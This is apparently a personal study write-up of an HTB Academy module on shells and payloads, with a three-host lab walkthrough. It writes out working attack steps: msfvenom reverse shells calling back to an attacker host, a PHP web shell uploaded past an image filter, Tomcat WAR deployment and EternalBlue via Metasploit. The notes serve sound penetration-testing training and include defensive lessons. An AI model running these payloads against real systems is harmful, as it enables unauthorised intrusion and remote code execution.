# Shells & Payloads (HTB Academy)

| | |
|---|---|
| Platform | HTB Academy (CPTS path) |
| Module | Shells & Payloads |
| Date | 2026-12-07 |
| Key techniques | Bind/reverse shells, msfvenom payloads, web shells (Laudanum/Antak/PHP), Tomcat manager WAR deploy, custom web-app file-upload bypass, MS17-010 EternalBlue, TTY upgrades |

## Summary

Module notes on getting an interactive shell on a host and keeping it: anatomy of bind vs reverse shells, payload types per OS, delivery and execution, web shells, and the Windows/Linux exploit flows. Ends with the defensive side (MITRE ATT&CK, detection, mitigations). The skills assessment chains three hosts from a foothold on an internal network.

> No module answers, flags or lab credentials here, following HTB Academy's rules.

## Core concepts

- **Bind shell** — target listens, attacker connects in. Breaks against inbound firewalls / NAT.
- **Reverse shell** — target connects *out* to the attacker's listener. Preferred, outbound is usually allowed.
- Listener on the attack host: `nc -lvnp 4444`.
- **Payload** = the code that gives execution; **shell** = the interactive session you land in.
- **RCE** (Remote Code Execution) = running your own code on a remote host over the network. The goal.

## Fingerprinting the OS

```bash
ping <ip>              # TTL ~128 = Windows, ~64 = Linux
nmap -O -v <ip>        # OS detection from TCP/IP stack
nmap -p139,445 --script smb-os-discovery <ip>   # Windows: leaks Computer name + OS build
nmap --script banner.nse <ip>                   # service banners
```

`smb-os-discovery` is gold on Windows — it hands you the hostname and build with **no exploit needed**.

## Windows payload file types

| Type | Use |
|---|---|
| **DLL** | inject / hijack → SYSTEM or UAC bypass |
| **.bat** | text DOS script, automate cmds |
| **VBS** | legacy scripting, mostly phishing/macros now |
| **.msi** | `msiexec` to install → elevated shell |
| **PowerShell** | .NET shell + scripting, huge toolkit |

## Payload generation + delivery

```bash
# windows reverse shell exe
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f exe -o shell.exe
# linux
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f elf -o shell.elf
# java/jsp WAR for Tomcat
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<ip> LPORT=4444 -f war -o shell.war
```

Transfer: Impacket (psexec/smbclient/wmi), SMB shares (C$, ADMIN$), FTP/TFTP/HTTP(S), or let Metasploit stage it.

## Web shells

- **Laudanum** — ready-made injectable shells for asp/aspx/jsp/php. On Kali/Parrot at `/usr/share/laudanum/`. Edit `allowedIps` before use; strip ASCII art/comments (AV signatures).
- **Antak** (Nishang) — ASP.NET/PowerShell web shell for Windows, at `/usr/share/nishang/Antak-WebShell/`. Set creds on line 14.
- **PHP** — upload a `.php`, often need to bypass an image-only filter (Burp: change `Content-Type` to `image/gif`; or prepend `GIF89a;` magic bytes).

A web shell is the initial foothold — upgrade it to a proper reverse shell for stability/persistence.

## Upgrading a limited shell (TTY)

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
# then: Ctrl+Z, stty raw -echo; fg, Enter
# no python? any of:
/bin/sh -i
perl -e 'exec "/bin/sh";'
awk 'BEGIN {system("/bin/sh")}'
```

A non-tty shell breaks `su`/`sudo`; upgrade before privesc. Then `sudo -l` and `id`.

## Prominent Windows exploits

| Exploit | Note |
|---|---|
| MS08-067 | SMB RCE (Conficker, Stuxnet) |
| **EternalBlue (MS17-010)** | SMBv1 RCE (WannaCry/NotPetya). Win2008 → Server 2016 |
| PrintNightmare | Print Spooler RCE → SYSTEM |
| BlueKeep (CVE-2019-0708) | RDP RCE |
| Zerologon (CVE-2020-1472) | Netlogon → Domain Admin in seconds |

---

## Skills assessment — methodology

Three internal hosts (`172.16.0.0/23`) reachable **only through a foothold box** you RDP into:

```bash
xfreerdp /v:<foothold> /u:<user> /p:'<pass>' /cert:ignore /bpp:16 /relax-order-checks -wallpaper +auto-reconnect
```

Pivot note: all attacks run **from the foothold**. Listeners/LHOST must use the foothold's internal IP (`ip a` → the `172.16.x.x` interface), never your VPN `tun0` — the targets can't route back to tun0.

RDP gotchas that cost me hours: `/bpp:8` triggers a "Cache Color Table" server bug → use `/bpp:16 /relax-order-checks`. The clipboard channel crashes the session, so **type commands, don't paste**.

### Host 1 — Apache Tomcat 10 (Windows)

Vector: authenticated **WAR upload** via the Tomcat Manager.

```bash
# hostname with no exploit at all:
nmap -p139,445 --script smb-os-discovery <ip>     # -> Computer name

# confirm creds actually work (the error page shows a FAKE tomcat:s3cret example — ignore it):
curl -I -u <user>:<pass> http://<ip>:8080/manager/html   # want HTTP 200, not 401
```

**Tomcat 10 trap:** Metasploit's `multi/http/tomcat_mgr_upload` authenticates and deploys, but the payload *fails to execute* — msf's java payload uses the old `javax.servlet` namespace and Tomcat 10 renamed it to `jakarta.servlet`. Fix: deploy a **source JSP** WAR instead (Tomcat compiles it fresh with the right namespace). Laudanum ships one:

```bash
# role is manager-gui → must use the HTML interface (CSRF-protected). Grab a session + nonce:
curl -su <user>:<pass> -c /tmp/cj http://<ip>:8080/manager/html -o /tmp/m.html
grep -o CSRF_NONCE=[0-9A-F]* /tmp/m.html          # take the value

# deploy Laudanum's prebuilt cmd.war with the cookie + nonce:
curl -su <user>:<pass> -b /tmp/cj \
  -F deployWar=@/usr/share/laudanum/jsp/cmd.war \
  "http://<ip>:8080/manager/html/upload?org.apache.catalina.filters.CSRF_NONCE=<nonce>"
# -> OK - Deployed application at context path [/cmd]

# run commands (dir is a cmd builtin → wrap in cmd.exe /c, let curl url-encode):
curl -G "http://<ip>:8080/cmd/cmd.jsp" --data-urlencode "cmd=cmd.exe /c dir C:\Shares"
```

### Host 2 — custom blog web-app (Ubuntu / Apache)

Vector: authenticated **file upload** in a custom app, bypassing an image check. No public exploit — reverse the app from its JS.

```bash
curl -s http://<host>/ -o /tmp/b.html        # identify the app (NOT WordPress — read the title)
# all AJAX hit ajax.php; app logic is in static/scripts/app.js
curl -s http://<host>/static/scripts/app.js | grep -ioE 'action: *"[a-z_]+"'   # list actions: login, upload_image...
```

Key findings that unlocked it:
- A **CSRF token** is set as an ajax header in an obfuscated inline `<script>` (hex-encoded header name, plaintext value) — grab it per-session.
- Login params were **not** `username`/`password` — the app had **debug mode on**, and a wrong guess leaked the real field names (`nick` / `pass`) in a PHP `Undefined index` notice.
- Upload rejects non-images via `getimagesize()`. Bypass = prepend `GIF89a;` so it reads as a valid GIF, keep the `.php` extension, send `type=image/gif`.
- The upload response returns the stored `path` → that's your shell URL.

```bash
echo 'GIF89a;'                       >  /tmp/sh.php
echo '<?php system($_GET["c"]); ?>'  >> /tmp/sh.php

# login (save cookie), then upload with the CSRF header:
curl -s -b /tmp/gc -c /tmp/gc -H "Csrf-Token: <tok>" \
  --data 'action=login&nick=<user>&pass=<pass>' "http://<host>/ajax.php"
curl -s -b /tmp/gc -H "Csrf-Token: <tok>" \
  -F "file=@/tmp/sh.php;type=image/gif" "http://<host>/ajax.php?action=upload_image"
# -> {"path":"data/i/XXXX.php"}

curl -G "http://<host>/data/i/XXXX.php" --data-urlencode "c=cat /path/to/flag"
```

### Host 3 — Windows Server 2016, SMBv1 (EternalBlue)

Hostname literally ended in `WINBLUE`; SMBv1 up, signing disabled → **MS17-010**.

```bash
nmap -p139,445 --script smb-os-discovery <ip>     # Computer name = answer; confirms Win2016
```
```
# metasploit
use exploit/windows/smb/ms17_010_psexec
set RHOSTS <ip>
set LHOST <foothold-internal-ip>
set LPORT 4448
run
# -> NT AUTHORITY\SYSTEM
cat "C:\\Users\\Administrator\\Desktop\\<flag>.txt"
```

## Lessons learned

- **Enumerate before you exploit.** Host 1's hostname and Host 3's whole answer came from one `smb-os-discovery` script — no shell needed.
- **Don't trust an error page's example creds.** Tomcat's 401/403 page shows a sample `tomcat:s3cret / manager-gui` config; I burned an hour treating it as real. Real creds came from the lab hint.
- **Know your target's version.** Tomcat 10's `javax`→`jakarta` rename silently breaks metasploit's java payloads. A source-JSP WAR sidesteps it.
- **Custom apps = read the JavaScript.** No CVE means the vuln is in how *this* app handles login/upload. Debug output and the app's own JS handed me the field names, endpoints, CSRF token and upload path.
- **File-upload filters are usually shallow.** `getimagesize()` only reads magic bytes — `GIF89a;` + a `.php` extension defeats it.
- **Defender view:** reverse shells beacon on odd ports (4444 = default meterpreter); web-app file uploads should be logged and AV-scanned; patching kills EternalBlue; least privilege and segmentation limit the blast radius once a boundary host falls.
